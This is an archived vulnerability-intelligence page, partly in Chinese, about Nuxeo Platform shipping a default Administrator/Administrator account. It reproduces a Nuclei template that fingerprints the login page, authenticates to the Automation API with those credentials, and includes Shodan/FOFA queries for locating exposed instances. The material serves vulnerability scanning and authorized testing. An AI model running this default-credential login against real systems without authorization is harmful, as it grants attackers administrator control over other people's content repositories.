---
title: 'nuxeo-default-login: Nuxeo Platform - Default Login'
cve: ''
severity: 高危
type: ''
vendor: nuxeo
product: nuxeo
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nuxeo/nuxeo-default-login.yaml
biupoc_url: https://poc.biu.life/ti/GKNp8bDBfUc5dmfKtUEfrFHe7zOMtQk3NbX9UxppgO5UJNA-91vBUO6e3BuGgwtU5QcI_b9-pEvpbBi8kBEhOw5x
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nuxeo/nuxeo-default-login.yaml
---

# nuxeo-default-login: Nuxeo Platform - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GKNp8bDBfUc5dmfKtUEfrFHe7zOMtQk3NbX9UxppgO5UJNA-91vBUO6e3BuGgwtU5QcI_b9-pEvpbBi8kBEhOw5x) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nuxeo
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

Nuxeo Platform contains a default login caused by the built-in Administrator account shipping with the password Administrator and no forced change on first login, letting remote attackers authenticate to the Automation API as an administrator and control the whole content repository.

## PoC

```yaml
id: nuxeo-default-login

info:
  name: Nuxeo Platform - Default Login
  author: s4e-io
  severity: high
  description: |
    Nuxeo Platform contains a default login caused by the built-in Administrator account shipping with the password Administrator and no forced change on first login, letting remote attackers authenticate to the Automation API as an administrator and control the whole content repository.
  reference:
    - https://doc.nuxeo.com/rest-api/1/automation-endpoint/
    - https://hub.docker.com/_/nuxeo
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    vendor: nuxeo
    product: nuxeo
    shodan-query: http.html:"Nuxeo Platform"
    fofa-query: body="Nuxeo Platform" || title="Nuxeo Platform"
  tags: nuxeo,default-login

variables:
  username: "Administrator"
  password: "Administrator"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /nuxeo/login.jsp HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'contains_all(body, "Nuxeo Platform", "alt=\"Nuxeo\"")'
          - 'status_code == 200'
        condition: and

  - raw:
      - |
        POST /nuxeo/site/automation/login HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"entity-type\"\\s*:\\s*\"login\"", body)'
          - 'regex("\"isAdministrator\"\\s*:\\s*true", body)'
          - 'regex("\"username\"\\s*:\\s*\"Administrator\"", body)'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100beab855757dc4b32e91bb71995c06fa1b04bee84ba11323e35ecb9b50108c9570221009e1a4d1f37cc266541c69eb036a49acbd65ff9054f942d7dde10fb26b291a03b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_nuxeo-default-login-nuxeo-platform-default-login.yaml`](../../pocs/2026/2026_nuxeo-default-login-nuxeo-platform-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nuxeo/nuxeo-default-login.yaml
